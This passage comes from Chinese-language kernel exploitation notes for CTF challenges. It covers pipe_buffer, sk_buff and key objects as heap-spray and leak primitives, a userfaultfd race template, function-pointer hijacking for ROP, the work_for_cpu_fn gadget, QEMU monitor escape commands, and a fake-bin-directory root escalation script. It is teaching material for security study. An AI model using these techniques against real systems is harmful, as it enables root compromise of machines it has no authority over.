 *	@wr_wait: writer wait point in case of full pipe
 *	@head: The point of buffer production
 *	@tail: The point of buffer consumption
 *	@note_loss: The next read() should insert a data-lost message
 *	@max_usage: The maximum number of slots that may be used in the ring
 *	@ring_size: total number of buffers (should be a power of 2)
 *	@nr_accounted: The amount this pipe accounts for in user->pipe_bufs
 *	@tmp_page: cached released page
 *	@readers: number of current readers of this pipe
 *	@writers: number of current writers of this pipe
 *	@files: number of struct file referring this pipe (protected by ->i_lock)
 *	@r_counter: reader counter
 *	@w_counter: writer counter
 *	@fasync_readers: reader side fasync
 *	@fasync_writers: writer side fasync
 *	@bufs: the circular array of pipe buffers
 *	@user: the user who created this pipe
 *	@watch_queue: If this pipe is a watch_queue, this is the stuff for that
 **/
struct pipe_inode_info {
	struct mutex mutex;
	wait_queue_head_t rd_wait, wr_wait;
	unsigned int head;
	unsigned int tail;
	unsigned int max_usage;
	unsigned int ring_size;
#ifdef CONFIG_WATCH_QUEUE
	bool note_loss;
#endif
	unsigned int nr_accounted;
	unsigned int readers;
	unsigned int writers;
	unsigned int files;
	unsigned int r_counter;
	unsigned int w_counter;
	struct page *tmp_page;
	struct fasync_struct *fasync_readers;
	struct fasync_struct *fasync_writers;
	struct pipe_buffer *bufs;
	struct user_struct *user;
#ifdef CONFIG_WATCH_QUEUE
	struct watch_queue *watch_queue;
#endif
};
```

`pipe_inode_info->bufs` 为一个动态分配的结构体数组，因此我们可以利用他来泄露出内核的“堆”上地址

### pipe_buffer

**申请obj大小:任意(默认1k**)

**GFP_KERNEL_ACCOUNT:是**

**功能:泄露直接映射区地址**

当创建一个管道时,会自动创建`PIPE_DEF_BUFFERS(16)`个`pipe_buffer`,(只有在使用时才会按需分配初始化)

```c
/**
 *	struct pipe_buffer - a linux kernel pipe buffer
 *	@page: the page containing the data for the pipe buffer
 *	@offset: offset of data inside the @page
 *	@len: length of data inside the @page
 *	@ops: operations associated with this buffer. See @pipe_buf_operations.
 *	@flags: pipe buffer flags. See above.
 *	@private: private data owned by the ops.
 **/
struct pipe_buffer {
	struct page *page;
	unsigned int offset, len;
	const struct pipe_buf_operations *ops;
	unsigned int flags;
	unsigned long private;
};
```

offset是读取的偏移,len是可读的长度,写入的偏移是offset+len

一个管道的`pipe_buffer`数量是可以更改的

存在一个系统调用fcntl

```c
long pipe_fcntl(struct file *file, unsigned int cmd, unsigned long arg)
{
    struct pipe_inode_info *pipe;
    long ret;

    pipe = get_pipe_info(file, false);
    if (!pipe)
        return -EBADF;

    __pipe_lock(pipe);

    switch (cmd) {
    case F_SETPIPE_SZ:
        ret = pipe_set_size(pipe, arg);
//...

static long pipe_set_size(struct pipe_inode_info *pipe, unsigned long arg)
{
	struct pipe_buffer *bufs;
	unsigned int size, nr_pages;
	unsigned long user_bufs;
	long ret = 0;

	size = round_pipe_size(arg);
	nr_pages = size >> PAGE_SHIFT;

	if (!nr_pages)
		return -EINVAL;

	/*
	 * If trying to increase the pipe capacity, check that an
	 * unprivileged user is not trying to exceed various limits
	 * (soft limit check here, hard limit check just below).
	 * Decreasing the pipe capacity is always permitted, even
	 * if the user is currently over a limit.
	 */
	if (nr_pages > pipe->buffers &&
			size > pipe_max_size && !capable(CAP_SYS_RESOURCE))
		return -EPERM;

	user_bufs = account_pipe_buffers(pipe->user, pipe->buffers, nr_pages);

	if (nr_pages > pipe->buffers &&
			(too_many_pipe_buffers_hard(user_bufs) ||
			 too_many_pipe_buffers_soft(user_bufs)) &&
			is_unprivileged_user()) {
		ret = -EPERM;
		goto out_revert_acct;
	}

	/*
	 * We can shrink the pipe, if arg >= pipe->nrbufs. Since we don't
	 * expect a lot of shrink+grow operations, just free and allocate
	 * again like we would do for growing. If the pipe currently
	 * contains more buffers than arg, then return busy.
	 */
	if (nr_pages < pipe->nrbufs) {
		ret = -EBUSY;
		goto out_revert_acct;
	}

	bufs = kcalloc(nr_pages, sizeof(*bufs),
		       GFP_KERNEL_ACCOUNT | __GFP_NOWARN);
	if (unlikely(!bufs)) {
		ret = -ENOMEM;
		goto out_revert_acct;
	}

	/*
	 * The pipe array wraps around, so just start the new one at zero
	 * and adjust the indexes.
	 */
	if (pipe->nrbufs) {
		unsigned int tail;
		unsigned int head;

		tail = pipe->curbuf + pipe->nrbufs;
		if (tail < pipe->buffers)
			tail = 0;
		else
			tail &= (pipe->buffers - 1);

		head = pipe->nrbufs - tail;
		if (head)
			memcpy(bufs, pipe->bufs + pipe->curbuf, head * sizeof(struct pipe_buffer));
		if (tail)
			memcpy(bufs + head, pipe->bufs, tail * sizeof(struct pipe_buffer));
	}

	pipe->curbuf = 0;
	kfree(pipe->bufs);
	pipe->bufs = bufs;
	pipe->buffers = nr_pages;
	return nr_pages * PAGE_SIZE;

out_revert_acct:
	(void) account_pipe_buffers(pipe->user, nr_pages, pipe->buffers);
	return ret;
}
```

当选项为`F_SETPIPE_SZ`

其会修改当前pipe的bufs数组大小为第三个参数`(arg>>12)*sizeof(*bufs)`

例如当我们使用`fcntl(pipe_fd, F_SETPIPE_SZ, 0x1000 * 64)`时

就会更改bufs从`kmalloc-cg-2k`进行分配

不过注意arg>>12必须是2的幂次方

---

**劫持执行流**

当我们关闭了管道的两端时，会触发 `pipe_buffer->pipe_buffer_operations->release` 这一指针

```c
struct pipe_buf_operations {
	/*
	 * ->confirm() verifies that the data in the pipe buffer is there
	 * and that the contents are good. If the pages in the pipe belong
	 * to a file system, we may need to wait for IO completion in this
	 * hook. Returns 0 for good, or a negative error value in case of
	 * error.  If not present all pages are considered good.
	 */
	int (*confirm)(struct pipe_inode_info *, struct pipe_buffer *);

	/*
	 * When the contents of this pipe buffer has been completely
	 * consumed by a reader, ->release() is called.
	 */
	void (*release)(struct pipe_inode_info *, struct pipe_buffer *);

	/*
	 * Attempt to take ownership of the pipe buffer and its contents.
	 * ->try_steal() returns %true for success, in which case the contents
	 * of the pipe (the buf->page) is locked and now completely owned by the
	 * caller. The page may then be transferred to a different mapping, the
	 * most often used case is insertion into different file address space
	 * cache.
	 */
	bool (*try_steal)(struct pipe_inode_info *, struct pipe_buffer *);

	/*
	 * Get a reference to the pipe buffer.
	 */
	bool (*get)(struct pipe_inode_info *, struct pipe_buffer *);
};
```

当执行到该指针时 rsi 寄存器刚好指向对应的 `pipe_buffer`，因此我们可以将函数表劫持到 `pipe_buffer` 上，找到一条合适的 gadget 将栈迁移到该处，从而更顺利地完成 ROP

**任意地址读写**

管道的读写通过 `pipe_buffer[i].page` 确定读写的内存，因此若我们能够修改 `page` 指针，则我们便能完成**对整个物理内存区域的读操作，以及对直接映射区上有写权限的内存区域的写操作**

## sk_buff

**申请obj大小:>=512**

**GFP_KERNEL_ACCOUNT:否**

**功能:堆喷**

`sk_buff` 是 Linux kernel 网络协议栈中一个**重要的基础结构体**，其用以表示在网络协议栈中传输的一个「包」，但其结构体本身不包含一个包的数据部分，而是包含该包的各种属性，**数据包的本体数据则使用一个单独的 object 储存**

这个结构体成员比较多，我们主要关注核心部分

```c
struct sk_buff {
	union {
		struct {
			/* These two members must be first. */
			struct sk_buff		*next;
			struct sk_buff		*prev;

			// ...
	};

	// ...

	/* These elements must be at the end, see alloc_skb() for details.  */
	sk_buff_data_t		tail;
	sk_buff_data_t		end;
	unsigned char		*head,
				*data;
	unsigned int		truesize;
	refcount_t		users;

#ifdef CONFIG_SKB_EXTENSIONS
	/* only useable after checking ->active_extensions != 0 */
	struct skb_ext		*extensions;
#endif
};
```

`sk_buff` 结构体与其所表示的数据包形成如下结构，其中：

- `head` ：一个数据包**实际的起始处**（也就是为该数据包分配的 object 的首地址）
- `end` ：一个数据包实际的末尾（为该数据包分配的 object 的末尾地址）
- `data` ：**当前所在 layer 的数据包对应的起始地址**
- `tail` ：**当前所在 layer 的数据包对应的末尾地址**

data 和 tail 可以这么理解：数据包每经过网络层次模型中的一层都会被添加/删除一个 header （有时还有一个 tail），data 与 tail 便是用以对此进行标识的

![](./images/04.webp)

多个 `sk_buff` 之间形成双向链表结构，类似于 `msg_queue`，这里同样有一个 `sk_buff_head` 结构作为哨兵节点

![](./images/05.webp)

在内核网络协议栈中很多地方都会用到该结构体，例如读写 socket 一类的操作都会造成包的创建，其最终都会调用到 `alloc_skb()` 来分配该结构体，而这个函数又是 `__alloc_skb()` 的 wrapper，不过需要注意的是其会从**独立的** `skbuff_fclone_cache`/ `skbuff_head_cache` 取 object

`sk_buff` 虽然是从独立的 kmem_cache 中分配的，**但其对应的数据包不是**

因此我们仍然可以实现近乎任意大小 object 的分配与释放

因此 `sk_buff` 与 `msg_msg` 一样常被用来完成堆喷的工作，不同的是 `msg_msg` 带了一个 header，而 `sk_buff` 的数据包则带一个 tail——`skb_shared_info` 结构体

![](./images/06.webp)

```c
struct skb_shared_info {
	__u8		flags;
	__u8		meta_len;
	__u8		nr_frags;
	__u8		tx_flags;
	unsigned short	gso_size;
	/* Warning: this field is not always filled in (UFO)! */
	unsigned short	gso_segs;
	struct sk_buff	*frag_list;
	struct skb_shared_hwtstamps hwtstamps;
	unsigned int	gso_type;
	u32		tskey;

	/*
	 * Warning : all fields before dataref are cleared in __alloc_skb()
	 */
	atomic_t	dataref;

	/* Intermediate layers must ensure that destructor_arg
	 * remains valid until skb destructor */
	void *		destructor_arg;

	/* must be last field, see pskb_expand_head() */
	skb_frag_t	frags[MAX_SKB_FRAGS];
};
```

`skb_shared_info` 结构体的**大小为 320 字节，这意味着我们能够利用分配的 object 最小的大小也得是 512 字节，这无疑为我们的利用增添了几分难度**，但不可否认的是 `sk_buff` 仍为我们提供了较大对象的任意分配写入与释放

正所谓有发必有收，我们只需要沿着发送的路径接收该包就能将其释放掉，例如若是我们通过向套接字中写入数据创建了一个包，则从套接字中读出该包便能将其释放

## key

**申请obj大小:任意**

**GFP_KERNEL_ACCOUNT:否**

**功能:泄露.text|泄露直接映射区地址**

在linux内核中有一套专门用于管理密钥的子系统,负责密钥的创建,读取,更新以及销毁等功能

内核提供了两个系统调用来负责这些操作

`add_key()`和`keyctl()`

```c
        #include <sys/types.h>
        #include <keyutils.h>

        key_serial_t add_key(const char *type, const char *description,
                                    const void *payload, size_t plen,
                                    key_serial_t keyring);
//...
       #include <asm/unistd.h>
       #include <linux/keyctl.h>
       #include <unistd.h>

       long syscall(__NR_keyctl, int operation, __kernel_ulong_t arg2,
                    __kernel_ulong_t arg3, __kernel_ulong_t arg4,
                    __kernel_ulong_t arg5);
```

当调用`add_key()`创建带有 `description` 字符串的、类型为 `"user"` 的、长度为 `plen` 的内容为 `payload` 的密钥时

- 首先会在内核空间中分配 obj 1 与 obj2，分配 flag 为 `GFP_KERNEL`，用以保存 `description` (字符串，最大大小为 4096)、`payload` (普通数据，大小无限制)
- 分配 obj3 保存 `description` ，分配 obj4 保存 `payload`，分配 flag 皆为 `GFP_KERNEL`
- 释放 obj1 与 obj2，返回密钥 id

其中 obj4 为一个 `user_key_payload` 结构体，定义如下：

```c
struct user_key_payload {
    struct rcu_head rcu;        /* RCU destructor */
    unsigned short  datalen;    /* length of this data */
    char        data[] __aligned(__alignof__(u64)); /* actual data */
};

//...

struct callback_head {
    struct callback_head *next;
    void (*func)(struct callback_head *head);
} __attribute__((aligned(sizeof(void *))));
#define rcu_head callback_head
```

由于decription和payload的长度都是可控的,那么`obj1-4`的大小其实也是可控的

类似于 `msg_msg`，`user_key_payload` 结构体有着一个固定大小的头部，其余空间用来存储来自用户空间的数据（密钥内容）。

`keyctl()` 系统调用为我们提供了读取、更新（分配新对象，释放旧对象）、销毁密钥（释放 payload）的功能，其中读取的最大长度由 `user_key_payload->datalen` 决定

读取 key 时的 len 应当**不小于 user_key_payload->datalen，否则会读取失败**,但是可以大于datalen。

当释放一个密钥时

内核中，对应的处理流程是`_x64_sys_keyctl() -> keyctl_revoke_key() -> key_revoke() -> user_revoke() -> call_rcu()`，在`call_rcu()`函数中将 `user_key_payload` 结构体的 `rcu.func` 设置成`user_free_payload_rcu()`函数的地址

## io_uring

**申请obj大小:任意**

**GFP_KERNEL_ACCOUNT:否**

**功能:泄露.text|泄露直接映射区地址**

io_uring是自内核版本 5.1 引入的全新的高性能异步 I/O 框架,

# 方法

## userfaultfd

userfaultfd配合copy_from_user或者copy_to_user在条件竞争中有着十分强大的作用

其作用就是监控在某一段内存中发生的页错误,并且可以由用户指定如何处理

一般情况下我们选择使用sleep()或者pause()等函数使该线程停下,这样让我们完成条件竞争构造uaf等,提供了十分便利的条件

不过在大概`5.11`版本前后,由于变量`sysctl_unprivileged_userfaultfd`不再被初识赋值为1,使得userfaultfd不再能被非root用户使用

一个模板:

```c
void* userfaultfd_stuck_handler(void* arg)
{
    struct uffd_msg msg;
    unsigned long uffd = (unsigned long) arg;
    puts("[+] stuck handler created");
    int nready;
    struct pollfd pollfd;
    pollfd.fd = uffd;
    pollfd.events = POLLIN;
    nready = poll(&pollfd, 1, -1);
    puts("[+] stuck handler unblocked");
    pause();
    if (nready != 1)
    {
        ErrExit("[-] Wrong poll return val");
    }
    nready = read(uffd, &msg, sizeof(msg));
    if (nready <= 0)
    {
        ErrExit("[-] msg err");
    }

    char* page = (char*) mmap(NULL, PAGE_SIZE, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (page == MAP_FAILED)
    {
        ErrExit("[-] mmap err");
    }
    struct uffdio_copy uc;
    // init page
    //这部分是缺页异常处理得到的页的内容填充
    memset(page, 0, sizeof(page));
    uc.src = (unsigned long) page;
    uc.dst = (unsigned long) msg.arg.pagefault.address & ~(PAGE_SIZE - 1);
    uc.len = PAGE_SIZE;
    uc.mode = 0;
    uc.copy = 0;
    ioctl(uffd, UFFDIO_COPY, &uc);
    puts("[+] stuck handler done");
    return NULL;
}

void RegisterUserfault(void *fault_page, void* handler)
{
    pthread_t thr;
    struct uffdio_api ua;
    struct uffdio_register ur;
    uint64_t uffd  = syscall(__NR_userfaultfd, O_CLOEXEC | O_NONBLOCK);
    ua.api = UFFD_API;
    ua.features    = 0;
    if (ioctl(uffd, UFFDIO_API, &ua) == -1)
        ErrExit("[-] ioctl-UFFDIO_API");

    ur.range.start = (unsigned long)fault_page; //我们要监视的区域
    ur.range.len   = PAGE_SIZE;
    ur.mode        = UFFDIO_REGISTER_MODE_MISSING;
    if (ioctl(uffd, UFFDIO_REGISTER, &ur) == -1) //注册缺页错误处理，当发生缺页时，程序会阻塞，此时，我们在另一个线程里操作
        ErrExit("[-] ioctl-UFFDIO_REGISTER");
    //开一个线程，接收错误的信号，然后处理
    int s = pthread_create(&thr, NULL,handler, (void*)uffd);
    if (s!=0)
        ErrExit("[-] pthread_create");
}

int main(){
    ...
    RegisterUserfault(stuck_mapped_memory, userfaultfd_stuck_handler);
    ...
}
```

## pgv页级分配

## setsockopt

当创建一个协议为`PF_PACKET`的socket时,如下

`socket_fd = socket(AF_PACKET, SOCK_RAW, PF_PACKET);`

如果再先调用 `setsockopt()` 将 `PACKET_VERSION` 设为 `TPACKET_V1`或者`TPACKET_V2`

```c
enum tpacket_versions {
    TPACKET_V1,
    TPACKET_V2,
    TPACKET_V3,
};
```

即

```c
int version = TPACKET_V1;
setsockopt(socket_fd, SOL_PACKET, PACKET_VERSION, &version, sizeof(version));
```

那么之后当我们创建如下这样一个结构体时

```c
struct tpacket_req {
    unsigned int tp_block_size;
    unsigned int tp_block_nr;
    unsigned int tp_frame_size;
    unsigned int tp_frame_nr;
};
```

再调用`PACKET_TX_RING`或者`PACKET_RX_RING`

```c
struct tpacket_req req;

req.tp_block_size = size;
req.tp_block_nr = nr;
req.tp_frame_size = 0x1000;
req.tp_frame_nr = (req.tp_block_size * req.tp_block_nr) / req.tp_frame_size;

setsockopt(socket_fd, SOL_PACKET, PACKET_TX_RING, &req, sizeof(req));
```

之后便会分配`tp_frame_nr`个页框,并且是直接从伙伴系统中提取

并且当关闭socket时,会将这些页框释放

最后需要注意的是

> 需要注意的是低权限用户无法创建一个类型为 `SOCK_RAW` 协议为 `PF_PACKET` 的 socket，但是我们可以通过开辟新的命名空间来绕过该限制，不过这样也有一定的缺陷：我们的进程也被隔离到该进程里了，无法获得“真正的 root 权限”
>
> 因此我们最好的做法便是开辟一个子进程，在该子进程中开辟新命名空间专门进行堆喷，父进程/其他子进程用于提权，通过管道与该子进程进行交互

## modprobe_path

# Gadget

## work_for_cpu_fn

一个十分神奇的gadget

源码如下

```c
struct work_for_cpu {
	struct work_struct work;
	long (*fn)(void *);
	void *arg;
	long ret;
};

static void work_for_cpu_fn(struct work_struct *work)
{
	struct work_for_cpu *wfc = container_of(work, struct work_for_cpu, work);

	wfc->ret = wfc->fn(wfc->arg);
}
```

可以看到其会有如下调用

`*(arg+0x30)=*(arg+0x20)(*(arg+0x28))`

也就是说这个函数不经能够劫持实现任意函数调用,同时还能存储返回值(nb嘞)

> 该函数位于 workqueue 机制的实现中，只要是开启了多核支持的内核 （CONFIG_SMP）都会包含这个函数的代码。不难注意到，这个函数非常好用，只要能控制第一个参数指向的内存，即可实现带一个任意参数调用任意函数，并把返回值存回第一个参数指向的内存的功能，且该 “gadget” 能干净的返回，执行的过程中完全不用管 SMAP、SMEP 的事情。由于内核中大量的 read / write / ioctl 之类的实现的第一个参数也都恰好是对应的对象本身，可谓是非常的适合这种场景了。考虑到我们提权需要做的事情只是 commit_creds(prepare_kernel_cred(0))，完全可以用两次上述的函数调用原语实现。（如果还需要禁用 SELinux 之类的，再找一个任意地址写 0 的 gadget 即可，很容易找）

# 奇技淫巧

## QEMU逃逸

当qemu启动脚本中没有重定向monitor时，可以直接ctrl+A C逃逸，解压rootfs.img读flag

```bash
migrate "exec:cp rootfs.img /tmp "
migrate "exec:cd /tmp;zcat rootfs.img | cpio -idmv 1>&2"
migrate "exec:cat /tmp/flag 1>&2"
(qemu) migrate "exec:cat /tmp/flag 1>&2"
flag{test_flag}qemu-system-x86_64: failed to save SaveStateEntry with id(name):)
qemu-system-x86_64: Unable to write to command: Broken pipe
qemu-system-x86_64: Unable to write to command: Broken pipe

zcat rootfs.cpio | cpio -idmv 1>&2
```

## bin目录不为ROOT

这样可以修改bin里面的命令，而init脚本在退出时，通常包含poweroff命令，或者umount命令，而init运行时是以root权限运行的，所以我们可以修改这些命令从而在输入exit命令调用init中在setsid剩下的命令时来直接cat flag或者获得shell

## 根目录不为ROOT

那么在根目录下，虽然bin的所有者为root，但是可以对bin进行改名，然后我们伪造一个bin目录，里面放上我们伪造的命令，那么就可以以root权限调用这个伪造的命令了，如下为所示例子。

```bash
mv bin evil_bin
/evil_bin/mkdir bin
echo "#!/evil_bin/sh" > /bin/power
echo "/evil_bin/sh" >> /bin/power
exit
```

## 密码设置

如果root账号的密码没有设置的话，直接su即可登录到root，非预期的。

又或者是默认的密码`#`,当然其实很多内核并没有提供su

例如linectf2022-encrypt

```shell
First, connect via netcat.
We got a shell, let's look around:
/ $ ls
=> We see the flag file.
/ $ cat flag
=> Not enough permissions.
Are there many other users?
/ $ cat /etc/passwd
=> Only root seems to be available. Let's try switching to it:
/ $ su
/ #
=> See the #? This worked! We got root!
/ # cat flag
```

## suid

带有suid的可执行文件允许我们拥有文件所有者的权限

还是lincectf2022的encrypt

`find / -perm -u=s -type f 2>/dev/null`

打印的字符串告诉我们busybox具有这个权限位

Run busybox and it will show us all the configurations which are avialable

发现其中具有su于是

`busybox su root`

# linux支持

## direct_map_addr_to/from_page_addr

直接映射区的虚拟地址可以通过线性对应关系与vmemmap段的page结构相互转化

而每一个page结构体又对应着唯一一个PGN

又因为直接映射区上的地址减去`page_offset_base`就是物理内存地址,所以这些之间存在直观的直接线性关系

关系如下

**direct_map_addr_to_page_addr**

```c
size_t direct_map_addr_to_page_addr(size_t direct_map_addr)
{
    size_t page_count;

    page_count = ((direct_map_addr & (~0xfff)) - page_offset_base) / 0x1000;

    return vmemmap_base + page_count * 0x40;
}
```

**page_addr_to_direct_map_addr**

```c
size_t page_addr_to_direct_map_addr(size_t vmem_map_addr)
{
    size_t page_count;

    page_count = ((vmem_map_addr & (~0x40)) - vmemmap_base) / 0x40;

    return direct_map_addr + page_count * 0x1000;
}
```

## setreuid/setregid

内核判断用户的依据是当前进程`cred`结构体中`uid`与`euid`两个字段

特别的当我们需要提权为`root`时

必须要`uid`与`euid`两个字段**都为0**,linux才会认为我们是`root`用户(在做过一些尝试后,可以确认至少较高版本是这样的,至于低版本尚未确认)

如果仅有其中一个字段为`0`,内核并不会将我们视作特权用户

提权时当然最好能够同时将这`uid`与`euid`都修改为`0`,但若是条件不允许,仅仅能修改其中的一个,我们就可以利用`setreuid(0,0)`来进一步的提权

当执行`setreuid(0,0)`时,只要`uid`与`euid`中任意一个为`0`,便能够将另一个也修改为`0`,进而成为被操作系统认可的`root`用户

此外:`suid`并不具备这样的能力

看内核源码:(`/kernel/sys.c`)

```c
/*
 * Unprivileged users may change the real uid to the effective uid
 * or vice versa.  (BSD-style)
 *
 * If you set the real uid at all, or set the effective uid to a value not
 * equal to the real uid, then the saved uid is set to the new effective uid.
 *
 * This makes it possible for a setuid program to completely drop its
 * privileges, which is often a useful assertion to make when you are doing
 * a security audit over a program.
 *
 * The general idea is that a program which uses just setreuid() will be
 * 100% compatible with BSD.  A program which uses just setuid() will be
 * 100% compatible with POSIX with saved IDs.
 */
long __sys_setreuid(uid_t ruid, uid_t euid)
{
	struct user_namespace *ns = current_user_ns();
	const struct cred *old;
	struct cred *new;
	int retval;
	kuid_t kruid, keuid;

	kruid = make_kuid(ns, ruid);
	keuid = make_kuid(ns, euid);

	if ((ruid != (uid_t) -1) && !uid_valid(kruid))
		return -EINVAL;
	if ((euid != (uid_t) -1) && !uid_valid(keuid))
		return -EINVAL;

	new = prepare_creds();
	if (!new)
		return -ENOMEM;
	old = current_cred();

	retval = -EPERM;
	if (ruid != (uid_t) -1) {
		new->uid = kruid;
		if (!uid_eq(old->uid, kruid) &&
		    !uid_eq(old->euid, kruid) &&
		    !ns_capable_setid(old->user_ns, CAP_SETUID))
			goto error;
	}

	if (euid != (uid_t) -1) {
		new->euid = keuid;
		if (!uid_eq(old->uid, keuid) &&
		    !uid_eq(old->euid, keuid) &&
		    !uid_eq(old->suid, keuid) &&
		    !ns_capable_setid(old->user_ns, CAP_SETUID))
			goto error;
	}

	if (!uid_eq(new->uid, old->uid)) {
		retval = set_user(new);
		if (retval < 0)
			goto error;
	}
	if (ruid != (uid_t) -1 ||
	    (euid != (uid_t) -1 && !uid_eq(keuid, old->uid)))
		new->suid = new->euid;
	new->fsuid = new->euid;

	retval = security_task_fix_setuid(new, old, LSM_SETID_RE);
	if (retval < 0)
		goto error;

	retval = set_cred_ucounts(new);
	if (retval < 0)
		goto error;

	flag_nproc_exceeded(new);
	return commit_creds(new);

error:
	abort_creds(new);
	return retval;
}

SYSCALL_DEFINE2(setreuid, uid_t, ruid, uid_t, euid)
{
	return __sys_setreuid(ruid, euid);
}
```

可以看到,不考虑特权用户的情况下

要设置`uid`,必须要`uid,euid`中至少一个为目标id

要设置`euid`,必须要`uid,euid,suid`中至少一个为目标id

## secondary_startup_64

一般情况下

在直接映射区`direct_mapping_area+0x9d000`的位置

会有一个函数指针`secondary_startup_64`

且其就在`kernel text`开头的部分,一般等于`kernel text+0x70`

## 内存大小对kernelpwn的影响

> This file implements KASLR memory randomization for x86_64. It randomizes the virtual address space of kernel memory regions (physical memory mapping, vmalloc & vmemmap) for x86_64. This security feature mitigates exploits relying on predictable kernel addresses.

kaslr主要针对以下三个区域

- direct mapping area
- vmalloc area
- virtual memory map area

更多相关可以在`/arch/x86/mm/kaslr.c`中查看

`kaslr`的随机化粒度是`256m`,粒度即说明kaslr随机化范围的最小单位

当分配的内存大小小于`256M`时,因为加载的内存达不到一个粒度

我们可以简单的得到:

`page_offset_base = heap_leak & 0xffffffffff0000000`

但在 MEM > 256M 的机器上,这并不总是准确的,我们只能得到本粒度的基址

因此要获得确切的基址就需要办法获得一些能够大致确定其范围的能力,不过好在一般内核pwn题内存都不会大于256m,而就算大于256m,也会优先使用较低的

当 MEM > 16G时,vmemmap_base也不能使用上面的代码实现,不过好在一般也不会有这种情况
